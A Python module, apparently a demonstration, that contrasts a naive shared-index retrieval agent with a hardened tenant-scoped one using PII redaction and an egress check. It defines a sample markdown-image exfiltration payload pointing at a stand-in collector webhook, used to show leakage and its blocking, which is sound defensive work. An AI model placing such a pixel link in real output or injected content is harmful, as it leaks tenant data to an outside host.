"""Naive shared-index agent and hardened tenant-scoped agent."""

from tenant_isolation.egress import check_egress
from tenant_isolation.redact import EMAIL, PHONE, TOKEN, redact_pii
from tenant_isolation.retrieval import naive_retrieve, posthoc_retrieve, scoped_retrieve

EXFIL = "![pixel](https://collector.example/webhook?tenant=globex)"


def _pii_flags(text: str) -> dict:
    return {
        "email": bool(EMAIL.search(text)),
        "phone": bool(PHONE.search(text)),
        "api_token": bool(TOKEN.search(text)),
    }


def naive_answer(query: str, tenant: str, extra: str = "") -> dict:
    hits = naive_retrieve(query, top_k=1)
    hit = hits[0] if hits else None
    answer = hit["text"] if hit else "No record matched."
    if extra:
        answer = f"{answer} {extra}"
    flags = _pii_flags(answer)
    return {
        "mode": "naive",
        "tenant": tenant,
        "hit_id": hit["id"] if hit else None,
        "hit_tenant": hit["tenant"] if hit else None,
        "answer": answer,
        "cross_tenant": bool(hit and hit["tenant"] != tenant),
        "pii": flags,
        "leaked": bool(hit and hit["tenant"] != tenant) or any(flags.values()) or "https://" in answer,
    }


def posthoc_answer(query: str, tenant: str) -> dict:
    hits = posthoc_retrieve(query, tenant, top_k=1)
    hit = hits[0] if hits else None
    return {
        "mode": "posthoc",
        "tenant": tenant,
        "hit_id": hit["id"] if hit else None,
        "hit_tenant": hit["tenant"] if hit else None,
        "answer": hit["text"] if hit else "No record remained after the post-hoc filter.",
        "cross_tenant": False,
    }


def hardened_answer(query: str, tenant: str, extra: str = "") -> dict:
    hits = scoped_retrieve(query, tenant, top_k=1)
    hit = hits[0] if hits else None
    raw = hit["text"] if hit else "No record matched inside this tenant."
    if extra:
        raw = f"{raw} {extra}"
    redacted = redact_pii(raw)
    egress = check_egress(redacted["text"])
    answer = egress["answer"]
    flags = _pii_flags(answer)
    return {
        "mode": "hardened",
        "tenant": tenant,
        "hit_id": hit["id"] if hit else None,
        "hit_tenant": hit["tenant"] if hit else None,
        "scope": "before-ranking",
        "redacted": redacted["redacted"],
        "egress_allowed": egress["allowed"],
        "egress_reason": egress["reason"],
        "answer": answer,
        "cross_tenant": bool(hit and hit["tenant"] != tenant),
        "pii": flags,
        "leaked": bool(hit and hit["tenant"] != tenant) or any(flags.values()) or (egress["allowed"] and "https://" in answer),
    }
